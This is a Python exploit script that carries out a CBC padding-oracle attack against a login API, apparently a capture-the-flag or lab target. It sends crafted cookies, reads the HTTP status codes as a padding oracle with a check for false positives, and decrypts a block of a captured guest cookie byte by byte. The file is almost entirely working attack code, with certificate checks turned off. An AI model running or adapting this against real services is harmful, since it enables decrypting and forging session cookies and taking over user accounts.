#!/usr/bin/env python3
import http.client
import ssl
import time
import json
import binascii

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

HOST = "dd726fd7-f7df-430d-b254-d1f0053f8e4e.172.31.102.101.nip.io"
conn = http.client.HTTPSConnection(HOST, context=ctx)

def oracle(cookie_hex):
    global conn
    for retry in range(5):
        try:
            conn.request("POST", "/api/login", json.dumps({"cookie": cookie_hex}), {"Content-Type": "application/json"})
            r = conn.getresponse()
            data = r.read()
            if r.status == 503:
                time.sleep(0.1 * (retry + 1))
                continue
            # 400 is invalid padding; anything else (401, 200) means padding is VALID
            return r.status != 400
        except Exception:
            time.sleep(0.1)
            conn = http.client.HTTPSConnection(HOST, context=ctx)
    return False

def decrypt_block(prev_block, target_block):
    D = bytearray(16)
    P = bytearray(16)
    for pos in range(15, -1, -1):
        pad_val = 16 - pos
        R = bytearray(16)
        # Set already known bytes
        for k in range(pos + 1, 16):
            R[k] = D[k] ^ pad_val
        
        found = False
        for g in range(256):
            R[pos] = g
            cookie_hex = binascii.hexlify(R + target_block).decode()
            time.sleep(0.025)
            if oracle(cookie_hex):
                if pos == 15:
                    # Check false positive by perturbing byte 14
                    R[14] ^= 1
                    cookie_fp = binascii.hexlify(R + target_block).decode()
                    time.sleep(0.025)
                    is_valid = oracle(cookie_fp)
                    R[14] ^= 1
                    if not is_valid:
                        # False positive (e.g. 0x02 0x02)
                        continue
                D[pos] = g ^ pad_val
                P[pos] = D[pos] ^ prev_block[pos]
                found = True
                print(f"  pos {pos:2d}: D={D[pos]:02x}, P={P[pos]:02x} ({chr(P[pos]) if 32 <= P[pos] < 127 else repr(P[pos])})")
                break
        if not found:
            raise RuntimeError(f"Failed to find valid byte at pos {pos}")
    return bytes(P)

if __name__ == "__main__":
    guest_hex = "8f4cb0d983a7926657a16b55b2ea21925747787131e5b45b69be0337f9ab62be4f0c866cd370a62a2c6ab51ddf4bf3883199bdaa4e31faafc479c66cf7593968"
    raw = binascii.unhexlify(guest_hex)
    b2 = raw[32:48]
    b3 = raw[48:64]
    print("[*] Decrypting guest block 3...")
    p3 = decrypt_block(b2, b3)
    print("[+] Decrypted guest block 3:", repr(p3))
